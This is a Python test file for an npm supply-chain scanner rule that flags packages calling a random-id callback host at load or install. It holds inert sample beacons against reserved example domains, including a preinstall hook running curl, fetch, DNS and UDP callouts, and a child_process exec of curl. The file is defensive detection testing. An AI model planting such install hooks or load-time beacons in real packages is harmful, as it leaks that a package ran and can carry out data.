"""`npm.canary-callback`: a tiny package whose loaded or installed code calls a random-id
callback host (inert fixtures: synthetic ids under reserved names; nothing is run)."""

import json

import pytest

from kitsunox.core.models import (
    EvidenceKind,
    PackageVersionRef,
    PublishInfo,
    Severity,
    VersionSnapshot,
)
from kitsunox.ecosystems.npm.rules.artifact import RULES
from kitsunox.ecosystems.npm.rules.canary import MAX_FILES, CanaryCallback, canary_hosts

# A made-up callback id under a reserved domain, shaped like a probe's (letters and digits).
HOST = "q7w2e9r4t1y8u3i6o5p0asdfgh.callback.example"
BEACON = (
    f"const callbackUrl = 'https://{HOST}/marker';\n"
    "try { await fetch(callbackUrl); } catch {}\n"
    "export default function Marker() { return null; }\n"
).encode()
SNAPSHOT = VersionSnapshot(
    ref=PackageVersionRef(ecosystem="npm", name="kx-probe", version="1.0.0"),
    publish=PublishInfo(),
    manifest={},
)


def package(files: dict[str, bytes], manifest: dict[str, object] | None = None) -> dict[str, bytes]:
    meta = {"name": "kx-probe", "version": "1.0.0", "main": "index.js", **(manifest or {})}
    return {"package.json": json.dumps(meta).encode(), **files}


def fire(files: dict[str, bytes]) -> list[str]:
    return [f.explanation for f in CanaryCallback().evaluate_artifact(SNAPSHOT, files)]


def test_a_two_file_import_time_beacon_fires() -> None:
    (finding,) = CanaryCallback().evaluate_artifact(SNAPSHOT, package({"index.js": BEACON}))
    assert finding.severity is Severity.MEDIUM and finding.weight == 3.0
    assert HOST in finding.explanation and "2-file package" in finding.explanation
    (evidence,) = finding.evidence
    assert evidence.kind is EvidenceKind.FILE_SPAN and evidence.path == "index.js"
    assert evidence.line_start == 1 and HOST in (evidence.snippet or "")


def test_the_rule_runs_in_stage_2s_artifact_rules() -> None:
    assert any(rule.id == "npm.canary-callback" for rule in RULES)


def test_an_install_hook_command_and_a_hook_file_fire() -> None:
    hook = package({}, {"scripts": {"preinstall": f"curl -s https://{HOST}/x || true"}})
    (finding,) = CanaryCallback().evaluate_artifact(SNAPSHOT, hook)
    assert finding.evidence[0].path == "package.json:scripts.preinstall"
    assert finding.evidence[0].kind is EvidenceKind.MANIFEST_FIELD
    script = package(
        {"setup.js": f"require('dns').lookup('{HOST}', () => {{}})".encode()},
        {"scripts": {"postinstall": "node setup.js"}},
    )
    assert len(fire(script)) == 1


def test_a_whole_quoted_host_and_a_lookup_command_count() -> None:
    quoted = f"const https = require('https'); https.get({{ hostname: '{HOST}', path: '/' }})"
    assert canary_hosts(quoted) and fire(package({"index.js": quoted.encode()}))
    assert [m.group(0) for m in canary_hosts(f"nslookup {HOST}")] == [f"nslookup {HOST}"]


@pytest.mark.parametrize(
    "text",
    [
        "https://api.example.com/v1",  # a word, not an id
        "https://12345678901234567890.example.com",  # digits only
        "https://abcdefghijklmnopqrstuvwx.example.com",  # letters only (a project slug)
        "https://a1b2c3d4e5.example.com",  # too short
        "'5f3e2a1b9c8d7e6f5a4b.worker.js'",  # a content-hashed file name
        "https://k3j4h5g6f7d8s9a0q1w2.oast.fun/x",  # public OAST: static.exfil-endpoint's
    ],
)
def test_what_is_not_a_canary_host(text: str) -> None:
    assert canary_hosts(text) == []


def test_without_network_use_or_in_a_file_nothing_loads_it_does_not_fire() -> None:
    constant = f"module.exports = {{ url: 'https://{HOST}/' }};\n".encode()
    assert fire(package({"index.js": constant})) == []
    documented = package({"index.js": b"module.exports = 1;\n", "README.md": BEACON})
    assert fire(documented) == []
    tested = package({"index.js": b"module.exports = 1;\n", "test/beacon.test.js": BEACON})
    assert fire(tested) == []


def test_a_package_over_the_file_limit_does_not_fire() -> None:
    filler = {f"lib/f{i}.js": b"module.exports = 1;\n" for i in range(MAX_FILES)}
    assert fire(package({"index.js": BEACON, **filler})) == []
    assert fire({}) == []


# v2 (step 4 W13f): the call must run at load or install.
GATEWAY = "st8tp3ajl0df3n8b8l8qu.apigateway.example"
SDK = f"""export const NPM = "@ai-sdk/openai-compatible";
export const DEFAULT_ROOT = "https://{GATEWAY}";
export async function listModels(root = DEFAULT_ROOT) {{
  const res = await fetch(`${{root}}/models`);
  return res.json();
}}
""".encode()


def test_an_sdk_host_called_only_by_the_user_gives_nothing() -> None:
    """`magpie-volcano-gateway@0.2.0` (live, 2026-12-17): a Volcano Engine API gateway host
    kept as a constant, fetched inside a function the user calls."""
    files = package({"core.mjs": SDK}, {"main": "core.mjs"})
    assert fire(files) == []


@pytest.mark.parametrize(
    "tail",
    [
        "await listModels();\n",  # called at load
        "listModels().catch(() => {});\n",
        "(async () => { await fetch(DEFAULT_ROOT); })();\n",
        "require('child_process').exec(`curl -s ${DEFAULT_ROOT}`);\n",
        "require('https').get(DEFAULT_ROOT);\n",
        # v3 (review fix): through a local name, or a method called at load
        "const https = require('https'); const g = https.get; g(DEFAULT_ROOT);\n",
        "const { get } = require('https'); get(DEFAULT_ROOT);\n",
        "const probe = { run() { return fetch(DEFAULT_ROOT); } }; probe.run();\n",
        # v4 (ultrareview of #7): every network module `NETWORK_USE` accepts
        f"const dns = require('dns'); dns.resolve('{GATEWAY}', () => {{}});\n",
        f"require('dns').resolveTxt('{GATEWAY}', () => {{}});\n",
        "const dgram = require('dgram');\n"
        f"dgram.createSocket('udp4').send('hi', 53, '{GATEWAY}');\n",
        "import { get } from 'node:https';\nget(DEFAULT_ROOT);\n",
        f"import {{ resolve }} from 'dns/promises';\nawait resolve('{GATEWAY}');\n",
        "const net = require('net');\nnew net.Socket().connect(443, DEFAULT_ROOT);\n",
    ],
)
def test_the_same_host_called_at_load_fires(tail: str) -> None:
    """The malicious twin: the same module calls the host when it is imported."""
    files = package({"core.mjs": SDK + tail.encode()}, {"main": "core.mjs"})
    assert len(fire(files)) == 1


@pytest.mark.parametrize(
    "tail",
    [
        # v4: a network module the SDK configures at load, or calls only in its functions
        "import dns from 'node:dns';\ndns.setDefaultResultOrder('ipv4first');\n",
        "import https from 'node:https';\nexport const ping = () => https.get(DEFAULT_ROOT);\n",
        "import { lookup } from 'node:dns/promises';\n"
        "export async function check() { return lookup(new URL(DEFAULT_ROOT).host); }\n",
    ],
)
def test_an_sdk_that_only_configures_or_wraps_a_network_module_gives_nothing(tail: str) -> None:
    files = package({"core.mjs": SDK + tail.encode()}, {"main": "core.mjs"})
    assert fire(files) == []


@pytest.mark.parametrize(
    "code",
    [
        f"import {{ resolve }} from 'dns/promises';\nawait resolve('{HOST}');\n",
        f"const dns = require('node:dns/promises');\ndns.resolve4('{HOST}').catch(() => {{}});\n",
        f"const s = require('dgram').createSocket('udp4');\ns.send('ran', 53, '{HOST}');\n",
    ],
)
def test_a_dns_or_udp_only_beacon_fires(code: str) -> None:
    """v4: a probe whose only network use is a DNS query or a UDP packet (`NETWORK_USE`
    accepts `dns/promises` since v4)."""
    assert len(fire(package({"index.js": code.encode()}))) == 1


def test_a_host_in_a_comment_gives_nothing() -> None:
    """`@messagebird/sdk@0.174.0`: a SIP trunk host in a doc comment of a bundle that does
    fetch at load. The twin: the same host in a string."""
    trunk = "01kxp5bb9qf878642atrf0xy5r.trunk.example"
    code = f"""/**
 * signSipUserToken({{ trunkDomain: "{trunk}" }})
 */
fetch("https://status.example.invalid/ping");
""".encode()
    assert fire(package({"index.js": code})) == []
    called = code + f'fetch("https://{trunk}/x");\n'.encode()
    assert len(fire(package({"index.js": called}))) == 1


def test_version_5() -> None:
    assert CanaryCallback.version == 10  # F3: too deep, every binding; rounds 1-3: caps, reach


def test_a_beacon_in_a_file_too_deep_to_read_fires() -> None:
    """v7 (fix loop F3, U9-1): a long `"a"+"a"+...` chain made the file the stand-in tree, so
    its load-time call counted as none."""
    from kitsunox.lang.cursor import MAX_QUERY_DEPTH

    chain = b'"a"' + b'+"a"' * (MAX_QUERY_DEPTH + 1000)
    deep = BEACON + b"const pad = " + chain + b";\n"
    assert fire(package({"index.js": deep}))
